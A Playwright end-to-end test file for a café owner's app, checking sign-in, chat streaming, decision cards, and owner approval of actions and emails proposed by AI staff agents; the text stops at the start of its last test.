// Owner journeys against the real application, PostgreSQL and the Agents API emulator.
const path = require("node:path");
const fs = require("node:fs");
const { test, expect } = require("playwright/test");
const { adminEmail, ownerEmail, ownerPassword } = require("./app-fixture.cjs");

const shots = process.env.OWNER_APP_SCREENSHOTS || path.resolve(__dirname, "../../.next/owner-app-screenshots");
fs.mkdirSync(shots, { recursive: true });
const url = () => process.env.OWNER_APP_URL;

async function signIn(page) {
  await page.goto(url() + "/");
  await page.fill("#email", ownerEmail);
  await page.fill("#password", ownerPassword);
  await page.getByRole("button", { name: "Sign in" }).click();
  // A closed mobile drawer does not mount a second hidden conversation list.
  await expect(page.locator(".aui-composer-root textarea")).toBeVisible({ timeout: 30_000 });
  const menu = page.getByRole("button", { name: /Open menu/ });
  const mobile = await menu.isVisible();
  if (mobile) await menu.click();
  await expect(page.locator(".rail .emp-item").first()).toBeVisible({ timeout: 30_000 });
  if (mobile) await page.getByRole("button", { name: "Close menu" }).click();
}
async function noHorizontalScroll(page) {
  expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
}
// An owner card stays in the conversation, readable without opening anything, after it is answered or
// closed, and it is never a step inside the working-steps group.
async function ownerCard(page, status) {
  // A card just answered says so before it folds into its record. Until then an earlier record can read the same.
  await expect(page.locator(".decision-fold[data-state]")).toHaveCount(0, { timeout: 15_000 });
  const card = page.locator(".owner-request, .decision", { hasText: status }).last();
  await expect(card).toBeVisible({ timeout: 15_000 });
  await expect(card.locator('xpath=ancestor::*[@data-slot="tool-fallback-root"]')).toHaveCount(0);
  return card;
}
// Every decision is one card (decision-card.tsx), the same in a conversation, on Home and in Work: a tap on a choice saves
// it with anything typed beside it. Send is only for words alone, or for a card that asks several things.
function questionCard(scope, question) {
  return scope.locator(".decision", { hasText: question }).last();
}
async function answerQuestion(card, { choose, text } = {}) {
  if (text) await card.getByRole("textbox").first().fill(text);
  await card.getByRole("button", { name: choose ?? /^Send( note)?$/, exact: true }).click();
}
async function capture(page, name, testInfo) {
  await page.waitForTimeout(400);
  await page.screenshot({ path: path.join(shots, `${testInfo.project.name}-${name}.png`) });
}
async function holdNextRequest(page, pattern, matches) {
  let startedResolve;
  let releaseResolve;
  let held = false;
  const started = new Promise(resolve => { startedResolve = resolve; });
  const gate = new Promise(resolve => { releaseResolve = resolve; });
  await page.route(pattern, async route => {
    if (!held && matches(route.request())) {
      held = true;
      startedResolve();
      await gate;
    }
    await route.continue();
  });
  // The held route must finish before reload or the next interception.
  // Playwright owns handler teardown; do not ignore route errors.
  return { started, release: () => releaseResolve(), unroute: () => page.unrouteAll({ behavior: "wait" }) };
}
const desktop = (testInfo) => testInfo.project.name === "desktop";
const savedMessage = '[data-slot="aui_message-text"]';

async function expectSavedThread(page) {
  await expect(page.locator(savedMessage).last()).toBeVisible();
}

async function loadUntilVisible(page, item) {
  await expectSavedThread(page);
  const earlier = page.getByRole("button", { name: "Load earlier messages" });
  while (!(await item.isVisible()) && await earlier.count()) {
    await earlier.click();
    await expect(page.getByRole("button", { name: "Loading earlier messages" })).toHaveCount(0);
  }
  await expect(item).toBeVisible();
}

// Measure before other scenarios schedule background work in the shared workspace.
test("returns to saved conversations without idle streams or repeated full reads", async ({ page, request }, testInfo) => {
  const idle = process.env.OWNER_LONG_IDLE === "1" ? 315_000 : 22_000;
  test.setTimeout(idle + 60_000);
  const streams = new Set();
  let catalogs = 0, probes = 0;
  page.on("request", request => {
    const url = new URL(request.url());
    if (/^\/api\/managed-conversations\/[^/]+\/events$/.test(url.pathname)) streams.add(request);
    if (url.pathname === "/api/managed-conversations") {
      if (!url.search) catalogs++;
      if (url.searchParams.has("activity")) probes++;
    }
  });
  page.on("requestfinished", r => streams.delete(r));
  page.on("requestfailed", r => streams.delete(r));
  await signIn(page);
  const times = [], frames = [];
  for (const luna of [true, false, true, false]) {
    const latest = page.locator(savedMessage).last();
    const previous = await latest.count() ? await latest.textContent() : null;
    if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
    const row = page.locator(".conv-item", { hasText: luna ? "Ready for Saturday's rush?" : "Tuesday and Wednesday came in" });
    // The authorized list may replace a row between locating and clicking it.
    // Capture the actual click once on the document, before navigation runs.
    // Playwright locator polling can add a backoff interval. Keep the original
    // timing too, and sample the matching rendered message inside the browser.
    await page.evaluate(({ previous, savedMessage }) => document.addEventListener("click", () => {
      performance.mark("select");
      window.messageFrame = new Promise(resolve => {
        const observer = new MutationObserver(() => {
          const row = [...document.querySelectorAll(savedMessage)].at(-1);
          if (!row?.textContent?.trim() || row.textContent === previous || !row.getClientRects().length) return;
          observer.disconnect();
          requestAnimationFrame(() => requestAnimationFrame(() =>
            resolve(Math.round(performance.now() - performance.getEntriesByName("select").at(-1).startTime))));
        });
        observer.observe(document.body, { childList: true, subtree: true, characterData: true, attributes: true });
      });
    }, { once: true, capture: true }), { previous, savedMessage });
    await row.click();
    await expect(page.locator(".title-pill")).toContainText(luna ? "Luna" : "Leo");
    frames.push(await page.evaluate(() => window.messageFrame));
    times.push(await page.evaluate(async () => {
      await new Promise(requestAnimationFrame);
      return Math.round(performance.now() - performance.getEntriesByName("select").at(-1).startTime);
    }));
    await expect(page.locator('[data-slot="aui_message-text"]').last()).toBeVisible();
  }
  await capture(page, "saved-return", testInfo);
  await page.waitForTimeout(1500);
  const providerReads = async () => (await request.get(process.env.OWNER_APP_AGENTS.replace(/\/v1$/, "") + "/fixture/history?activity")).json();
  const initialReads = await providerReads();
  const before = catalogs;
  await page.waitForTimeout(idle);
  const finalReads = await providerReads();
  console.log("IDLE_PROVIDER_PAGES", { sessions: finalReads.sessionPages - initialReads.sessionPages,
    items: finalReads.itemPages - initialReads.itemPages });
  expect(finalReads).toEqual(initialReads);
  console.log("SAVED_RETURN", { times, frames, idle, streams: streams.size, fullReads: catalogs - before, probes });
  expect(streams.size).toBe(0);
  expect(catalogs).toBe(before);
  expect(probes).toBeGreaterThan(0);
  await expect(page.getByText("Reconnecting", { exact: true })).toHaveCount(0);
});

test("rejects a wrong password, then opens the workspace from real data", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await page.goto(url() + "/");
  await page.fill("#email", ownerEmail);
  await page.fill("#password", "wrong");
  await page.getByRole("button", { name: "Sign in" }).click();
  await expect(page.locator(".form-error")).toContainText("didn't match");
  await page.fill("#password", ownerPassword);
  // The right password while the sign-in service is down, out of reach or limiting tries: the page never blames it.
  const failure = page.locator(".form-error"), token = "**/auth/v1/token*", open = { "Access-Control-Allow-Origin": "*" };
  for (const [answer, words] of [[route => route.fulfill({ status: 503, headers: open, contentType: "application/json", body: JSON.stringify({ code: 503, msg: "Fixture outage" }) }), "can't be reached"],
    [route => route.fulfill({ status: 429, headers: open, contentType: "application/json", body: JSON.stringify({ code: 429, error_code: "over_request_rate_limit", msg: "Fixture limit" }) }), "Too many tries"], [route => route.abort(), "can't be reached"]]) {
    await page.route(token, answer);
    await page.getByRole("button", { name: "Sign in" }).click();
    await expect(failure).toContainText(words);
    await expect(failure).not.toContainText("didn't match");
    await capture(page, "sign-in-unreachable", testInfo);
    await page.unroute(token);
  }
  await page.getByRole("button", { name: "Sign in" }).click();
  await expect(page.locator(".rail .biz b")).toHaveText("Harbor Quay Café");
  await expect(page.locator(".rail .emp-item")).toHaveCount(5);
  await expect(page.locator(".lede")).toContainText("3 decisions need you");
  await expect(page.locator(".deck .decision-top")).toContainText("1 of 3");
  await expect(page.locator(".strip .mark")).toHaveCount(5);
  // The real owner grid must fill the viewport; a clipped element can still
  // satisfy toBeVisible(). Native trial click verifies actual hit-testing.
  await expect.poll(async () => {
    const [main, rail] = await Promise.all([page.locator(".main").boundingBox(), page.locator(".rail").boundingBox()]);
    return main && rail ? Math.abs(main.height - rail.height) : Infinity;
  }).toBeLessThanOrEqual(1);
  await page.locator('.deck [data-slot="tool-fallback-approval"] button').first().click({ trial: true });
  await noHorizontalScroll(page);
  await capture(page, "home-light", testInfo);
  await page.emulateMedia({ colorScheme: "dark" });
  await expect(page.locator('.deck [data-slot="tool-fallback-approval"]').first()).toBeVisible();
  await capture(page, "home-dark", testInfo);
});

test("shows a staff member's Done as sent, and waits for a reply only to words they typed", async ({ page }, testInfo) => {
  const plan = id => ({ id, author: "manager", body: `Put sign ${id} on the counter\nGoal: Sell at least 1 Mocha`, at: "2026-12-24T10:00:00Z", awaiting: true, plan: true });
  const messages = [plan("one"), plan("two")], sent = [];
  await page.route("**/api/staff*", async route => {
    if (route.request().method() === "POST") {
      const body = route.request().postDataJSON(); sent.push(body);
      messages.push({ id: body.id, author: "staff", body: body.text, at: new Date().toISOString() });
      for (const message of messages) if (message.id === body.replyTo) message.awaiting = false;
      return route.fulfill({ status: 202 });
    }
    return route.fulfill({ json: { name: "Sam", messages } });
  });
  await page.goto(url() + "/");
  await page.fill("#email", ownerEmail);
  await page.fill("#password", ownerPassword);
  await page.getByRole("button", { name: "Sign in" }).click();
  const plans = page.getByRole("region", { name: "A plan for you" }), working = page.getByLabel("Assistant is working");
  await expect(plans).toHaveCount(2, { timeout: 30000 });
  await plans.first().getByRole("button", { name: "Done", exact: true }).click();
  await expect(plans).toHaveCount(1);
  expect(sent).toMatchObject([{ text: "Done", replyTo: "one" }]);
  // Nothing is expected back, so nobody looks busy and the next plan can be answered at once.
  await expect(plans.getByRole("button", { name: "Done", exact: true })).toBeEnabled();
  await expect(working).toHaveCount(0);
  await noHorizontalScroll(page);
  await capture(page, "staff-done", testInfo);
  await page.getByRole("textbox", { name: "Message Luna" }).fill("Are we out of oat milk?");
  await page.getByRole("button", { name: "Send", exact: true }).click();
  await expect(plans.getByRole("button", { name: "Done", exact: true })).toBeDisabled();
  await expect(working).toBeVisible();
});

test("shows saved questions on Home and Work before the complete catalog without enabling stale answers", async ({ page }, testInfo) => {
  const statuses = [];
  page.on("response", response => {
    if (new URL(response.url()).pathname === "/api/staff") statuses.push(response.status());
  });
  await signIn(page);
  // On first discovery the application records native questions for this account.
  await expect(page.locator(".lede")).toContainText(/decision.*need|caught up/, { timeout: 30000 });
  const held = await holdNextRequest(page, "**/api/managed-conversations", request => request.method() === "GET");
  try {
    const start = Date.now();
    const opening = page.waitForResponse(r => r.url().endsWith("/api/workspace") && r.request().headers()["x-aicafe-opening"]);
    await page.reload();
    await held.started;
    const { recordedQuestions } = await (await opening).json();
    const count = recordedQuestions.reduce((sum, group) => sum + group.count, 0);
    // The desktop journeys answer the seeded questions before mobile runs.
    if (desktop(testInfo)) expect(count).toBeGreaterThan(0);
    await expect(page.locator(".lede")).toContainText("Checking what needs you");
    await expect(page.locator(".deck")).toHaveCount(0);
    if (count) await expect(page.locator(".lede")).toContainText(count === 1 ? "One saved question." : count + " saved questions.");
    else await expect(page.locator(".lede")).toHaveText("Checking what needs you…");
    console.log("SAVED_QUESTIONS_BEFORE_CATALOG", testInfo.project.name, Date.now() - start);
    await capture(page, "home-checking-questions", testInfo);
    if (!desktop(testInfo)) await page.getByRole("button", { name: "Open menu" }).click();
    await page.locator(".nav-item", {hasText:"Work"}).click();
    const preview = page.getByRole("region", { name:"Saved questions" });
    await expect(preview).toHaveCount(count ? 1 : 0);
    if (count) await expect(preview).toBeVisible();
    await expect(preview.getByRole("button")).toHaveCount(0);
    await expect(page.locator(".banner")).toContainText(/Checking conversations|Loading your team's work/);
    await expect(page.getByText("Nothing to show yet")).toHaveCount(0);
    await noHorizontalScroll(page);
    await capture(page, "work-checking-questions", testInfo);
    expect(statuses).toContain(204);
    expect(statuses).not.toContain(403);
  } finally { held.release(); await held.unroute(); }
  await expect(page.getByRole("region", {name:"Saved questions"})).toHaveCount(0);
  await expect(page.getByRole("heading", {name:"Work",exact:true})).toBeVisible();
});

test("a refused conversation start keeps the text, explains the failure and reuses the same request", async ({ page }, testInfo) => {
  await signIn(page);
  const starts = [];
  await page.route("**/api/workforce/*/conversations", async route => {
    starts.push(route.request().postDataJSON().requestId);
    if (starts.length === 1) {
      await route.fulfill({ status: 409, json: { error: "This employee is being updated. Try again." } });
    } else await route.continue();
  });
  const message = "Review counter stock after a refused start " + testInfo.project.name;
  const composer = page.locator(".aui-composer-root textarea");
  await composer.fill(message);
  await composer.press("Enter");
  await expect(composer).toHaveValue(message);
  await expect(page.getByRole("alert").filter({ hasText: "This employee is being updated" })).toBeVisible();
  await capture(page, "refused-start", testInfo);
  expect(starts).toHaveLength(1);
  await composer.press("Enter");
  await expect(page.locator('[data-slot="aui_user-message-root"]', { hasText: message })).toHaveCount(1);
  await expect(page.locator(".title-pill")).toContainText("Luna");
  expect(starts).toEqual([starts[0], starts[0]]);
});

test("owner decision lifecycle: Home answer persists; owner chat in a standing-work thread does not settle its question", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  // In the conversation, the open question reads top to bottom: who asks, the title, the facts, the choices.
  await page.locator(".conv-item", { hasText: "Tuesday and Wednesday came in" }).click();
  const openCard = questionCard(page, "Second opener on Tuesday and Wednesday");
  await expect(page.getByRole("region", { name: "Leo needs your answer" })).toHaveCount(1);
  await expect(openCard).toContainText("+$148 a week");
  await openCard.scrollIntoViewIfNeeded();
  await capture(page, "owner-question-thread-open", testInfo);
  await page.goto(url() + "/");
  const deck = page.locator(".deck");
  // The deck shows the employee's question itself: its words and its choices, answered in place.
  const asked = deck.locator('[data-slot="tool-fallback-approval"]').first();
  await expect(asked).toBeVisible();
  const question = ((await deck.locator(".decision-ask b").first().textContent()) ?? "").trim();
  expect(question.length).toBeGreaterThan(10);
  const choice = "Approve it for four weeks";
  await expect(asked.getByRole("button").first()).toContainText(choice);
  // Nothing typed, nothing to send. The arrow then takes the colour of the employee who asked.
  const primaryButton = deck.getByRole("button", { name: "Send note", exact: true });
  await expect(primaryButton).toBeDisabled();
  await asked.getByRole("textbox").fill("Let me think");
  await expect(primaryButton).toBeEnabled();
  // Resolve the actual inherited native palette in the browser, including
  // relative OKLCH colors, rather than assuming the retired ink background.
  const themeColors = await primaryButton.evaluate(button => {
    const probe = document.createElement("span");
    probe.style.backgroundColor = "var(--accent)";
    probe.style.color = "#fff";
    button.append(probe);
    const expected = {background: getComputedStyle(probe).backgroundColor, text: getComputedStyle(probe).color};
    probe.remove();
    const actual = getComputedStyle(button);
    return {expected, actual:{background:actual.backgroundColor,text:actual.color}};
  });
  await expect(primaryButton).toHaveCSS("background-color", themeColors.expected.background);
  expect(themeColors.actual.text).toBe(themeColors.expected.text);
  await capture(page,"owner-question-pending",testInfo);
  // One tap is the whole answer.
  await asked.getByRole("textbox").fill("");
  // The lists take their time to be read again.
  let read; const slow = new Promise(resolve => { read = resolve; }), late = async route => { await slow; await route.continue(); };
  await page.route("**/api/managed-conversations", late);
  await asked.getByRole("button").first().click();
  // The card itself says so at once, then leaves for the next one. Nothing pops up at the bottom.
  await expect(deck.locator(".decision-said")).toContainText("Sent to Leo", { timeout: 500 });
  await capture(page, "owner-question-tapped", testInfo);
  await expect(page.locator(".toast")).toHaveCount(0);
  await expect(page.locator(".deck .decision-top:visible")).toContainText("1 of 2");
  // The next card can be answered meanwhile: the server is what checks an answer.
  await expect(deck.locator('.decision:visible [data-slot="tool-fallback-approval"]').getByRole("button").first()).toBeEnabled();
  await expect(deck).not.toContainText("Refresh this decision");
  read();
  await expect(page.locator(".lede")).toContainText("2 decisions need you");
  await page.goto(url() + "/#work");
  await expect(page.locator("section[aria-label='Needs you'] :is(.decision:visible,.lrow)")).toHaveCount(2);
  await expect(page.locator("section[aria-label='Working now'] .lrow").filter({ hasText: "Waiting for you" })).toHaveCount(0);
  await page.goto(url() + "/");
  await page.locator(".conv-item", { hasText: "Tuesday and Wednesday came in" }).click();
  await expect(page.locator(".title-pill")).toContainText("Leo");
  // The answer is the question's native tool result: the conversation shows the question and what was answered.
  // Answered, it folds to one line with the question and the choice, and opens to the full record.
  const answered = await ownerCard(page, choice);
  await expect(answered).toContainText("Second opener on Tuesday and Wednesday");
  await expect(answered.getByRole("button", { name: "Send", exact: true })).toHaveCount(0);
  await answered.scrollIntoViewIfNeeded();
  await capture(page, "owner-question-settled", testInfo);
  await answered.locator(".owner-line").click();
  await expect(answered.locator(".owner-line")).toHaveText("Second opener on Tuesday and Wednesday · " + choice);
  await expect(answered).toContainText(question);
  await expect(answered).toContainText("+$148 a week");
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("I'll go ahead with", { timeout: 15_000 });
  await capture(page,"owner-question-answered",testInfo);
  // This phase needs the preceding confirmed answer; do not depend on another
  // independently scheduled test mutating the shared provider fixture.
  await page.goto(url() + "/");
  const waiting = async () => Number((await page.locator(".lede b").textContent()).match(/\d+|One/)?.[0].replace("One", "1") ?? 0);
  await expect.poll(waiting).toBe(2);
  const before = await waiting();
  await page.locator(".conv-item", { hasText: "Daniel can't make" }).click();
  await expect(page.locator(".title-pill")).toContainText("Olivia");
  const composer = page.getByRole("textbox", { name: /Message Olivia/ });
  const yes = page.getByRole("button", { name: "Yes, bring Priya in", exact: true });
  await expect(yes).toBeEnabled();
  await composer.fill("How much would Priya cost for the shift?");
  await page.locator(".aui-composer-root").getByRole("button", { name: "Send", exact: true }).click();
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("still yours", { timeout: 15_000 });
  // Routine runs write into a standing-work thread too, so only the question's own answer settles it there.
  await expect(yes).toBeEnabled();
  await page.goto(url() + "/");
  await expect.poll(waiting).toBe(before);
  await page.locator(".conv-item", { hasText: "Daniel can't make" }).click();
  await answerQuestion(questionCard(page, "Bring Priya in"), { choose: "Yes, bring Priya in" });
  await ownerCard(page, "Yes, bring Priya in");
  await expect(yes).toHaveCount(0);
  await page.goto(url() + "/");
  await expect.poll(waiting).toBe(before - 1);
});

test("streams a reply, shows working state, and keeps history after reload", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  // Idle threads finish their authorized snapshot and release the tail.
  const streams = new Set();
  const opened = [];
  page.on("request", request => {
    if (request.method() === "GET" && /^\/api\/managed-conversations\/[^/]+\/events$/.test(new URL(request.url()).pathname)) { streams.add(request); opened.push(new URL(request.url()).pathname); }
  });
  page.on("requestfinished", request => streams.delete(request));
  page.on("requestfailed", request => streams.delete(request));
  const streamPaths = () => [...streams].map(request => new URL(request.url()).pathname);
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expect(page.locator('[data-aui="root"] table')).toContainText("Espresso bar");
  await expect.poll(streamPaths).toEqual([]);
  const lunaStream = opened.at(-1);
  expect(lunaStream).toBeTruthy();
  const root=page.locator(".aui-thread-root");
  const employeeTone=()=>root.evaluate(el=>getComputedStyle(el).getPropertyValue("--emp").trim());
  const lunaAccent=await employeeTone();
  expect(lunaAccent).toMatch(/^#[0-9a-f]{6}$/i);
  const shell=page.locator('[data-slot="aui_composer-shell"]');
  // A saved answer keeps its native text as plain text; a card appears only when the employee composes one.
  await expect(page.getByText("9–11 AM rush is covered")).toBeVisible();
  await expect(page.getByText("Checked Saturday's rota")).toBeHidden();
  await expect(root.locator('[data-slot="reasoning-trigger"]')).toHaveCount(0);
  await expect(root.locator('[data-slot="aui_message-text"]').filter({ hasText: "9–11 AM rush is covered" })).toBeVisible();
  const input = page.getByRole("textbox", { name: /Message Luna/ });
  await input.fill("Can you check pastry waste for the last two weeks?");
  const sent = [];
  page.on("request", r => {
    if (r.method() === "POST" && /^\/api\/managed-conversations\/[^/]+$/.test(new URL(r.url()).pathname)) sent.push(r);
  });
  await input.evaluate(el => el.addEventListener("keydown", () => performance.mark("submit"), { once: true }));
  await input.press("Enter");
  const echo = await page.evaluate(async () => {
    while (![...document.querySelectorAll('[data-slot="aui_user-message-root"]')].some(el => el.innerText.includes("pastry waste")))
      await new Promise(requestAnimationFrame);
    await new Promise(requestAnimationFrame);
    return Math.round(performance.now() - performance.getEntriesByName("submit").at(-1).startTime);
  });
  await expect(page.locator("[data-slot=aui_user-message-root]").last()).toContainText("pastry waste");
  await expect(page.locator(".working-pill", { hasText: "Working…" })).toHaveCount(0);
  await expect(page.getByRole("button", { name: "Stop", exact: true })).toBeVisible();
  await expect(page.getByRole("button", { name: "Stop", exact: true })).toHaveCount(1);
  await expect(shell).toHaveAttribute("data-running","true");
  await expect(shell).not.toHaveCSS("box-shadow","none");
  await expect(page.locator(".aui-user-message-content").last()).toHaveCSS("background-image",/linear-gradient/);
  await expect(page.getByRole("button",{name:"Stop",exact:true})).toHaveCSS("background-image",/linear-gradient/);
  await page.screenshot({path:path.join(shots,`${testInfo.project.name}-theme-running.png`)});
  await expect(page.getByRole("button", { name: "Stop", exact: true })).toBeVisible();
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("I'll post what I find here", { timeout: 20_000 });
  await expect(page.locator(".working-pill")).toHaveCount(0, { timeout: 20_000 });
  await expect(shell).not.toHaveAttribute("data-running","true");
  await capture(page, "thread-light", testInfo);
  await page.emulateMedia({colorScheme:"dark"});
  await expect(root).toHaveCSS("background-color","rgb(0, 0, 0)");
  expect(await employeeTone()).toBe(lunaAccent);
  await capture(page,"thread-dark",testInfo);
  await page.emulateMedia({colorScheme:"light"});
  await page.locator(".conv-item", { hasText: "Tuesday and Wednesday came in" }).click();
  await expect(page.locator(".title-pill")).toContainText("Leo");
  await expect.poll(() => opened.at(-1)).not.toBe(lunaStream);
  await expect.poll(streamPaths).toEqual([]);
  const avatarAccent=await page.locator(".title-pill .mark").evaluate(el=>getComputedStyle(el).getPropertyValue("--hue").trim());
  expect(avatarAccent).toMatch(/^#[0-9a-f]{6}$/i);
  expect(await employeeTone()).toBe(avatarAccent);
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expect.poll(() => opened.at(-1)).toBe(lunaStream);
  await expect.poll(streamPaths).toEqual([]);
  expect(await employeeTone()).toBe(lunaAccent);
  await expect(page.locator("[data-slot=aui_message-text]", { hasText: "I'll post what I find here" })).toBeVisible();
  expect(sent).toHaveLength(1);
  expect(sent[0].headers()["x-aicafe-employee-id"]).toBeTruthy();
  console.log("FOLLOW_UP", { echo, server: (await sent[0].response()).headers()["server-timing"], responseMs: sent[0].timing().responseStart, bytes: sent[0].postDataBuffer()?.length });
  await page.reload();
  await expect(page.locator("[data-slot=aui_user-message-root]", { hasText: "pastry waste" })).toBeVisible({ timeout: 30_000 });
  await expect(page.locator("[data-slot=aui_message-text]", { hasText: "I'll post what I find here" })).toBeVisible();
});

// Native MCP approvals: the session holds the request until the owner answers, in Assistant UI's own approval card.
for (const { title, conversation, employee, ask, request, decision, outcome } of [
  { title: "allows", conversation: "Ready for Saturday's rush?", employee: "Luna", ask: "Ask a colleague to review Saturday staffing.",
    request: "Assign a Saturday staffing review?", decision: "Approve", outcome: "Approved. I'll ask a colleague to review Saturday staffing." },
  { title: "denies", conversation: "Tuesday and Wednesday came in", employee: "Leo", ask: "Ask a colleague to review Saturday staffing.",
    request: "Assign a Saturday staffing review?", decision: "Decline", outcome: "Understood, I won't assign that review." },
]) {
  test(`a native approval holds the employee until the owner ${title} it`, async ({ page }, testInfo) => {
    await signIn(page);
    if (!desktop(testInfo)) await page.getByRole("button", {name:/Open menu/}).click();
    await page.locator(".conv-item", { hasText: conversation }).click();
    const composer = page.getByRole("textbox", { name: new RegExp("Message " + employee) });
    await composer.fill(ask);
    await page.locator(".aui-composer-root").getByRole("button", { name: /^Send(?: direction)?$/ }).click();
    const allow = page.getByRole("button", { name: "Approve", exact: true });
    await expect(allow).toBeVisible({ timeout: 20_000 });
    await expect(allow).toHaveCount(1);
    await expect(page.getByRole("button", { name: "Decline", exact: true })).toHaveCount(1);
    await expect(page.getByText(request)).toBeVisible();
    await expect(page.getByRole("status").filter({hasText:"Delivery unconfirmed"})).toHaveCount(0);
    // The owner reads the message to be sent on the card itself, as words, not as the call's input.
    const card = await ownerCard(page, "Messaging a colleague");
    await expect(card).toContainText("Review Saturday staffing");
    await noHorizontalScroll(page);
    await expect(page.locator('[data-slot="tool-fallback-args"]')).toHaveCount(0);
    // While it waits, the request is listed on Work as needing the owner.
    await page.goto(url() + "/#work");
    const waiting = page.locator("section[aria-label='Needs you'] :is(.decision,.lrow)", { hasText: "Assign a Saturday staffing review" });
    await expect(waiting).toHaveCount(1);
    if (!desktop(testInfo)) await page.getByRole("button", {name:/Open menu/}).click();
    await page.locator(".conv-item", { hasText: conversation }).click();
    const receipt = page.waitForResponse(r => r.url().endsWith("/approvals") && r.request().method() === "POST");
    await page.getByRole("button", { name: decision, exact: true }).click();
    const response = await receipt;
    expect(response.status()).toBe(202);
    expect(response.request().postDataJSON()).toMatchObject({ decision: decision === "Approve" ? "approve" : "deny" });
    await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText(outcome, { timeout: 20_000 });
    await expect(allow).toHaveCount(0);
    await page.goto(url() + "/#work");
    await expect(waiting).toHaveCount(0);
  });
}

// An employee's email is the owner's to send: Send sends it from the owner's Gmail, Decline drops it, and
// without a Google connection that allows sending, Send says so on the card and nothing is sent.
test("an employee's email shows as the email and is sent only by the owner's Send", async ({ page }, testInfo) => {
  await signIn(page);
  // The sender shown while the card is open is bound to the approval.
  // The actual server below has no Google grant and must refuse the send.
  await page.route("**/api/workforce/action-preview", route => route.fulfill({json:{places:[{service:"gmail",account:"orders@example.test",binding:"displayed-grant"}]}}));
  if (!desktop(testInfo)) await page.getByRole("button", {name:/Open menu/}).click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await page.getByRole("textbox", { name: /Message Luna/ }).fill("Email supplier@example.test that we can meet at 8 pm tomorrow.");
  await page.locator(".aui-composer-root").getByRole("button", { name: /^Send(?: direction)?$/ }).click();
  const card = page.getByRole("region", { name: /wants your yes/ }).last();
  const send = card.getByRole("button", { name: "Send", exact: true });
  await expect(send).toBeVisible({ timeout: 20_000 });
  await expect(card).toContainText("Meeting tomorrow");
  await expect(card.locator("dl > div")).toHaveText(["Fromorders@example.test", "Tosupplier@example.test"]);
  await expect(card).toContainText("We can meet at 8 pm tomorrow.");
  await expect(card.locator("[data-slot=tool-fallback-root]")).toHaveCount(0);
  await noHorizontalScroll(page);
  expect((await send.boundingBox()).height).toBeGreaterThanOrEqual(44);
  const label = await card.locator("dt").first().boundingBox();
  const address = await card.locator("dd").first().boundingBox();
  expect(address.x-label.x).toBeLessThanOrEqual(60);
  await capture(page, "gmail-email-card", testInfo);
  // The fixture café has not connected Google: Send explains, and the card stays open.
  const attempt = page.waitForRequest(r=>r.url().endsWith("/approvals") && r.method()==="POST");
  await send.click();
  expect((await attempt).postDataJSON()).toMatchObject({decision:"approve",bindings:{gmail:"displayed-grant"}});
  await expect(card.getByRole("alert")).toContainText("Connect Google in Connections", { timeout: 20_000 });
  await expect(send).toBeEnabled();
  const receipt = page.waitForResponse(r => r.url().endsWith("/approvals") && r.request().method() === "POST" && r.ok());
  await card.getByRole("button", { name: "Decline", exact: true }).click();
  expect((await receipt).request().postDataJSON()).toMatchObject({ decision: "deny" });
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("Declined. Nothing was sent.", { timeout: 20_000 });
  const discarded = await ownerCard(page, "Email declined");
  await capture(page, "gmail-email-discarded", testInfo);
  await discarded.locator(".owner-line").click();
  await expect(discarded).toContainText("supplier@example.test");
  await expect(page.locator(".decision").getByRole("button", { name: "Send", exact: true })).toHaveCount(0);
});

test("a Work link opened during chat navigation survives the transition and browser history", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  // Follow a fragment as soon as the browser installs the chat entry. A delayed
  // router commit used to replace Work with the previous chat after popstate.
  await page.evaluate(() => {
    const follow = () => {
      if (!location.hash.startsWith("#thread-")) return;
      navigation.removeEventListener("currententrychange", follow);
      queueMicrotask(() => { location.hash = "work"; });
    };
    navigation.addEventListener("currententrychange", follow);
  });
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  const routines = page.locator("section[aria-label='Regular work']");
  await expect(routines).toBeVisible();
  await expect(page).toHaveURL(/#work$/);
  await page.goBack();
  await expect(page).toHaveURL(/#thread-/);
  await expect(page.locator(".title-pill")).toContainText("Luna");
  await page.goForward();
  await expect(routines).toBeVisible();
  await expect(page).toHaveURL(/#work$/);
});

test("opening a chat from Work never exposes the Home draft as the chat composer", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  const input = page.getByRole("textbox", { name: "Message Luna" });
  await input.fill("Keep this draft on Home");
  await page.locator(".nav-item", { hasText: "Work" }).click();
  await expect(input).toHaveCount(0);
  // Check every DOM commit. A final screenshot misses the old composer that can
  // briefly accept input while the native remote thread list is switching.
  await page.evaluate(() => {
    window.wrongComposer = false;
    new MutationObserver(() => {
      const picker = document.querySelector('.aui-composer-root [aria-label$="Choose who to ask"]');
      if (picker && !picker.closest("[inert]")) window.wrongComposer = true;
    }).observe(document.body, { subtree: true, childList: true, attributes: true, attributeFilter: ["inert"] });
  });
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await input.fill("First keystrokes on return");
  await expect(page.locator(".title-pill")).toContainText("Luna");
  await expect(page.locator("[data-slot=aui_message-text]").last()).toBeVisible();
  expect(await page.evaluate(() => window.wrongComposer)).toBe(false);
  await expect(input).toHaveValue("First keystrokes on return");
  await expect(page.locator(".aui-composer-root").getByRole("button", { name: /^Send(?: direction)?$/ })).toBeEnabled();
});

test("a recurring routine request stays open after its turn ends and creates a routine only after a yes; Decline has no effect", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  const conversation = "Ready for Saturday's rush?";
  const openConversation = () => page.locator(".conv-item", { hasText: conversation }).click();
  const work = () => page.locator(".nav-item", { hasText: "Work" }).click();
  await openConversation();
